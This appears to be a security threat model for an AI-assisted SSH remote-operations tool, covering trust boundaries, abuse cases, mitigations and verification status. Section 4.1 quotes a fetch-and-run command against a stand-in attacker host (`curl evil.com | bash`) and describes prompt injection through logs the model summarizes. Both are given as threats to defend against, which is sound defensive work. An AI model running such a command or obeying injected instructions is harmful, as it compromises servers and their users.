# Shellaxon Threat Model

This document describes the security boundaries of the implemented system, not the
intended one. Where a boundary is enforced but has not been exercised against real
infrastructure, §6 says so explicitly.

Revision note: an earlier version of this document described a Phase 1 build with no
executor, no SSH transport, and no credential vault, and listed host-key pinning and
credential storage as out of scope. All three are now implemented and enforced. Leaving
that text in place would have misdescribed the shipped system, so §1–§5 were rewritten
against the code and §6 records what remains unverified.

---

## 1. System Overview & Assets

Shellaxon provides AI-assisted remote operations without surrendering control of remote
execution primitives. Protected assets:

1. **Remote Target Integrity & Confidentiality** — remote servers and services reachable
   over SSH, and the data on them.
2. **Local Machine & Credential Confidentiality** — SSH passwords, private keys and
   passphrases; AI provider API keys; local environment files; terminal scrollback.
3. **Execution Decision Integrity** — the assurance that only human-reviewed,
   cryptographically bound, unexpired operations are executed, against the endpoint the
   user was actually looking at.
4. **Audit Chain Integrity** — the tamper-evident chronological log of evaluations,
   approvals and outcomes.
5. **Local Data Durability** — host profiles, groups, settings, conversation history and
   workspace layout must not be silently destroyed by a version change, a corrupted file,
   or a partially completed deletion.

---

## 2. Trust Boundaries

```
[ Untrusted External Zone ]
  - AI providers (LLM output is untrusted input, always)
  - Remote SSH servers: shell output, SFTP listings, host keys, error strings
  - The network path to either of the above
───────────────────────────────── [ Boundary 1: Provider & Network Policy ]
[ Native Rust — Network Egress ]
  - Closed provider enum → fixed official endpoints; HTTPS only; Ollama loopback only
  - Redirects never followed; ambient system proxy never inherited
  - Bounded response size, timeout, retry count and in-flight request count
───────────────────────────────── [ Boundary 2: SSH Transport & Host Identity ]
[ Native Rust — Transport ]
  - Host key verified against a pinned fingerprint; first trust is an explicit user act
  - changed key refused by default; one-shot, time-limited, endpoint-bound challenges
  - Bounded exec output; per-operation generation guard
───────────────────────────────── [ Boundary 3: Frontend Isolation ]
[ Frontend UI Layer (Svelte 5 / WebView) ]
  - Renders terminal, dialogs, panels; receives user input
  - Untrusted for authorization or security state — the native side re-derives everything
  - Strict CSP (`script-src 'self'`, `connect-src 'self' ipc:`); capability `core:default`
  - Every native event payload is re-validated at runtime in TypeScript, field by field
───────────────────────────────── [ Boundary 4: Restricted Tauri IPC ]
[ Native Security Domain (Rust Engine) ]
  - SecurityBroker: deny-by-default policy, single-use grants, bounded replay tombstones
  - Closed capability enum; canonical SHA-256 digest; typed command assembly only
  - Tamper-evident hash-chained audit log
  - Session generation guards; bounded queues throughout
───────────────────────────────── [ Boundary 5: Credential Isolation ]
[ OS Credential Store ]
  - Windows Credential Manager / macOS Keychain / Secret Service, via keyring
  - Only storage location for passwords, private keys, passphrases and API keys
  - Secret-bearing request types derive Deserialize only, so they cannot be echoed back
───────────────────────────────── [ Boundary 6: Local Storage ]
[ Local Filesystem ]
  - Atomic temp-file replacement; corrupted files backed up, never overwritten
  - Unreadable (newer-schema) files protected against write for the process lifetime
  - Bounded file size, line count and record count
───────────────────────────────── [ Boundary 7: Execution Boundary ]
[ Operating System & Remote Target ]
  - PTY channels; SFTP subsystem; local/dynamic/remote port forwards; local serial console; local TIL shell; gated remote exec; pinned-certificate RDP desktop (no clipboard/audio/drive redirection)
```

---

## 3. Threat Agents

1. **Compromised or hallucinating AI model** — supplies a destructive or deceptive
   operation, or injects instructions through data it was asked to summarize.
2. **Malicious frontend / XSS attacker** — exploits the webview to bypass a review
   dialog, alter approved parameters, replay a grant, or forge a native event payload.
3. **Malicious or compromised remote server** — returns hostile shell output, oversized
   data, crafted filenames, symlinks, or a changed host key; races SFTP operations.
4. **Network attacker (MITM)** — presents a substituted host key on first connect, or
   tampers with the provider connection.
5. **Local unprivileged process** — reads or modifies on-disk data: audit log,
   persisted configuration, staging files, terminal buffers.
6. **The user, acting in error** — approves an operation they misread, deletes a host
   while work is in flight, or edits an endpoint mid-approval. Not an attacker, but the
   design must fail safely for them too.

---

## 4. Abuse Cases & Mitigations

### 4.1 Malicious AI Suggestion / Prompt Injection

**Threat:** The model suggests a destructive payload (`curl evil.com | bash`) disguised
as a health check, or hides instructions in a log file it was asked to summarize.

**Mitigations:**
- AI suggestions are never executed. They become typed `OperationProposal` values that a
  human must approve in a native dialog.
- Capability and parameters come from a closed enum with a strict grammar. AI-returned
  shell, PowerShell, path or URL strings are never executed.
- `classify_risk` tags generic shell commands as High or Critical; `SuggestOnly` and
  `confirm_per_operation` deny by default.
- The review dialog renders the literal command assembled natively from typed data, not a
  model-supplied label.
- Diagnostic context is filtered and redacted before it is sent (§4.9).

### 4.2 IPC Approval Confusion & Parameter Replacement

**Threat:** An attacker crafts an approval call with a valid digest but a substituted
command or target.

**Mitigations:**
- Approval accepts only `proposal_id`, `digest` and the user's confirmation. It does not
  accept replacement host, session, command or capability strings.
- The broker compares the caller's digest against the stored and recomputed digest, and
  verifies host, session, generation, endpoint and policy revision bindings.
- A proposal can be in flight for only one approval at a time; a concurrent second
  request fails closed rather than opening a second dialog.
- SFTP tickets are matched field by field (path, size, hash, filename, session,
  generation) before execution; a mismatch discards the ticket and its staging file.

### 4.3 Approval Replay

**Threat:** A captured grant is resubmitted to execute the operation more than once.

**Mitigations:**
- Grants carry an OS-random single-use nonce (CSPRNG).
- The grant is removed on **every** exit path, including success, and a bounded
  cryptographic replay tombstone is recorded.
- A replay fails closed. Tombstones are pruned on expiry and capped, evicting oldest
  first — the entry closest to expiry, which is the correct thing to drop.

### 4.4 Expiry & TOCTOU

**Threat:** An operation is approved but held until conditions or policy change.

**Mitigations:**
- Proposals and grants enforce a validity window; expiry checks fail closed at
  `now >= expires_at_utc`, at approval time, not only at construction.
- Policy revision and session generation are part of the binding, so a stale approval
  cannot be consumed against a newer policy or a reconnected session.

### 4.5 Stale Authorization After Endpoint Edit

**Threat:** The user approves a proposal while looking at host *A*; host *A* was edited to
point at a different address after the proposal was created. The approval is then
executed against an endpoint the user is no longer looking at.

**Mitigations:**
- Editing a host's address or port is treated as an endpoint change — it redefines what
  the host is.
- An endpoint change closes that host's live sessions, which cascades into cancelling its
  AI requests, invalidating its pending proposals and tearing down its PTY, SFTP and port
  forwards.
- The UI states plainly that sessions were closed and that approvals against the old
  address no longer apply, rather than leaving the user to notice a vanished terminal.

### 4.6 Host Key Substitution (MITM)

**Threat:** An attacker presents a substituted key on first connect, or a key that changed
since the user trusted it.

**Mitigations:**
- First trust requires explicit user confirmation; the endpoint and fingerprint are shown
  in a native dialog, not in the webview.
- A changed key is refused by default.
- Challenges are one-shot, time-limited, and bound to the endpoint and the connection
  attempt; they are invalidated on disconnect, reconnect and endpoint edit.
- Pinned keys are keyed by endpoint and survive restarts; deleting a host retains its pin
  unless the user explicitly asks to drop it.

### 4.7 Malicious or Compromised Remote Server

**Threat:** The remote side returns oversized output, crafted filenames, symlinks, or
error strings carrying credentials; or races a transfer.

**Mitigations:**
- Exec and SFTP output are read with hard byte caps and control timeouts; a peer cannot
  make the app buffer unbounded data.
- Remote paths are normalised and length-bounded before use.
- SFTP download targets are type-checked and written via `.part` + atomic replace;
  symlinks and path replacement fail closed.
- Uploads commit through `hardlink` from a randomly named remote temp file, not `rename`.
  A link fails atomically if the target exists, whereas `rename` would silently replace
  it — so the target cannot be overwritten even if it appears mid-transfer. The temp file
  is opened with `EXCLUDE` (so it cannot be pre-created), the target is checked for
  existence both before and after the transfer, and the staging file is held open from
  the integrity check through the upload so it cannot be swapped by path.
- Remote error text and third-party library errors are scrubbed of credential shapes and
  length-bounded before they reach the terminal or the session error event (§4.10).
- Remote text is sanitised before it is displayed or handed to the AI as context.

### 4.8 Local Malicious Process

**Threat:** An unprivileged local process reads or rewrites application data.

**Mitigations:**
- Credentials live only in the OS credential store, not in application files.
- The audit log is append-only and hash-chained; local verification detects modified
  content, sequence gaps and broken links.
- Staging files are created exclusively (`create_new`, so a pre-existing file is never
  adopted) and cleaned up on failure. On Unix they are created with mode `0600`; on
  Windows the file inherits the ACL of the per-user staging directory, which is the
  platform's normal model — there is no cheap equivalent of `0600`.
- Unreadable files are write-protected for the process lifetime, so a newer-version file
  cannot be replaced with empty defaults.

### 4.9 Secret Leakage into AI Context

**Threat:** Diagnostic context sent to a provider contains environment variables, private
keys or tokens.

**Mitigations:**
- Automatic exclusion of `.env`, `.pem`, `.key`, `id_rsa` and similar files.
- Multi-pattern redaction covering unclosed private keys, API keys (OpenAI, GitHub,
  GitLab, Slack, AWS, Google), authorization headers, bearer/basic tokens, URL
  credentials, session cookies and field-shaped credentials.
- An unterminated private key marker redacts from the marker to the end of the text.
- Hard byte cap with UTF-8-safe truncation.

### 4.10 Secret Leakage through Error Messages

**Threat:** A third-party library error, an OS error, or a provider response body echoes a
credential into a message shown to the user.

**Mitigations:**
- Untrusted error text is scrubbed through the same pattern set as AI context — one
  shared implementation, so the two cannot drift apart.
- Scrubbing is applied at the boundary where an error becomes user-visible (terminal
  content and the session error event), not at each construction site, so new failure
  paths are covered by construction.
- Scrubbed strings are length-bounded.
- Field-shaped credentials are matched before shape-specific patterns; running them last
  would swallow and relabel a marker an earlier pass had written.

### 4.11 Audit Log Modification

**Threat:** An attacker edits audit records to conceal unapproved actions.

**Mitigations:**
- Append-only SHA-256 hash chain; deterministic length-prefixed canonical event hashing.
- Local verification detects modified content, sequence gaps and broken links.
- Closed audit detail codes, so caller-supplied strings cannot enter audit records or
  event hashes.

### 4.12 Resource Exhaustion

**Threat:** A bug or an impatient user drives the app into unbounded state.

**Mitigations:**
- Bounded: terminal buffer lines, PTY command queue, concurrent SFTP transfers, AI
  stream buffer, accumulated message size, conversation count and length, pending
  proposals, active grants, replay tombstones, and the audit log file.
- AI requests have a concurrency cap; exceeding it is refused with an actionable message
  rather than exhausting sockets or the provider's rate limit.

### 4.13 Half-Completed Host Deletion

**Threat:** A deletion partly fails — a credential remains in the OS store — but is
reported as a clean success.

**Mitigations:**
- Deletion follows a fixed order: block new work, cancel in-flight work, stop resources,
  **verify** release, remove credentials, remove the record, apply the pin rule, audit.
- Resource release is confirmed by re-reading the session list, not by trusting the
  disconnect call's return value.
- Each credential is removed independently and failures are collected; the report names
  what was removed and what was not.
- The audit detail code distinguishes a complete cleanup from a partial one.
- The UI reports "the host was deleted, but there are problems: …" rather than a clean
  success.

### 4.14 Data Destruction on Version Change or Corruption

**Threat:** A newer-version file is overwritten with defaults, or a corrupt file is lost.

**Mitigations:**
- A file whose schema version exceeds the supported version is refused and protected
  against writes, with an actionable message.
- Corrupted files are backed up to `*.corrupted.bak` before defaults are used, and are
  deliberately *not* protected — overwriting a corrupt file loses nothing.
- Older schema versions load and survive an upgrade rather than being treated as
  unreadable.
- Unknown fields are rejected rather than silently ignored.
- Writes are atomic via a temp file and replace.

---

## 5. Design Invariants

Any change must preserve these:

1. AI output is untrusted input. No AI-supplied string reaches a shell, a path or a URL.
2. Execution consumes typed capability data. The display preview string is never executed.
3. Only a human-reviewed, digest-bound, unexpired grant executes anything, and it executes
   at most once.
4. Credentials exist only in the OS credential store and are never returned for display.
5. A file the build cannot read is never written over.
6. Every queue, buffer and log has a bound.
7. Errors and audit records never contain secret material.
8. An unverifiable teardown is reported as unverified, not as success.

---

## 6. Verification Status

Stated plainly, because the distinction matters for release.

**Verified by automated tests** (backend: 411 unit tests passed + 1 ignored, plus 29 integration/E2E tests; frontend: 148 passed across 15 files — as of the 2026-09-20 run): the broker
invariants (single-use grants, replay tombstones, expiry, bounded stores), typed
capability and digest binding, endpoint-change authorization revocation, host-deletion
ordering including the partial-failure path, storage protection and upgrade behaviour,
queue bounds, credential redaction and error sanitisation, provider endpoint policy and
redirect/proxy behaviour, and runtime validation of native event payloads.

**Verified against a real transport** — the Docker-backed suite
(`src-tauri/tests/e2e_docker.rs`, run via `tests/e2e/run.sh`) drives the real transport
against a **disposable containerized OpenSSH server**: SSH connect and authentication
(password and key file), host-key verification including pin capture and changed-key
refusal, PTY channels (echo, resize, Ctrl-C, exit, unicode, client disconnect), SFTP
transfers and guarded mutations, and local (L) port forwarding carrying real bytes through
the tunnel. This exercises a *disposable* server only; no operator-owned server has been
used.

**Verified by code inspection only** — the guarantee is enforced in the code path but has
not been exercised against real infrastructure:

- **Dynamic (D) and remote (R) forwarding**: both are exercised end-to-end against an
  in-process SSH test server (real `direct-tcpip` / `forwarded-tcpip` channels), not
  against a real OpenSSH server. Remote-forward restrictions are documented in
  `docs/security/remote-forward-threat-design.md`.
- **Serial and TIL local transports**: exercised against an in-process TCP-loopback
  serial actor and a real local PTY on the build host. Physical serial hardware,
  packaged GUI acceptance, and Unix openpty were not run.
- **RDP viewer**: exercised against an in-process IronRDP server with a self-signed
  certificate, proving first-use fingerprint surfacing, changed-pin rejection before
  authentication, NLA completion, exact RGBA frame delivery, and keyboard/mouse
  delivery. No Microsoft Windows RDP host, RDP gateway, or packaged desktop has been
  used; the pin is trust-on-first-use and depends on the user comparing the displayed
  fingerprint. See `docs/security/rdp-threat-design.md`.
- **Session-teardown cascade**: the cascade from a session ending into AI-request
  cancellation, proposal invalidation and PTY/SFTP/port-forward teardown is exercised
  against in-process fakes as *call sequencing*. The real-transport suite above observes
  the release of the sockets and PTY/SFTP/port-forward resources themselves, but the
  AI-cancellation and proposal-invalidation arms remain fake-only, and none of it has run
  against an operator-owned server.
- **Windows Credential Manager**: the keyring path is implemented and failure to delete is
  reported, but it has not been tested against a real locked or unavailable store.
- **Hardware-backed keys**: not implemented.
- **Code signing and installer behaviour**: not implemented.

**Performed — dependency vulnerability scan:** `cargo audit` (RustSec) and `npm audit`
run in CI (`.github/workflows/ci.yml`) and locally. The latest run reports no known
vulnerabilities and a single documented exemption (`RUSTSEC-2023-0071`, `rsa`, no upstream
fix). The scan date is recorded with each run.

**Not performed:**

- Fuzzing / property tests for the proposal parser, path grammar, provider URL policy and
  the ANSI/event decoders.
- An end-to-end acceptance run against an operator-owned, non-disposable server.

This section should be revised as each of those is completed, and the revision dated.

---

## 7. Residual Risks

1. **Real-transport guarantees are only partly proven.** SSH, PTY, SFTP and local port
   forwarding are now exercised against a disposable containerized OpenSSH server
   (`tests/e2e/run.sh`). What remains unproven is behaviour against an operator-owned,
   non-disposable server, and the AI-cancellation / proposal-invalidation arms of the
   teardown cascade.
2. **Local audit immutability is not guaranteed.** The hash chain is tamper-evident against
   in-chain modification but cannot prevent tail truncation or full-log replacement on
   local storage without an authenticated external checkpoint.
3. **Context redaction is heuristic.** Conservative regexes and byte caps will not match
   every novel or obfuscated credential format; user review of exported context remains
   necessary.
4. **Host OS trust.** Root- or kernel-level compromise of the local machine defeats
   application-level controls, including process memory and window buffers.
5. **The AI provider sees what you send it.** Redaction reduces but does not eliminate what
   a diagnostic context discloses; a provider is an external party by construction.
6. **A pinned host key is only as good as the first trust decision.** If the user confirms
   a fingerprint without verifying it out of band, pinning preserves the mistake rather
   than correcting it.
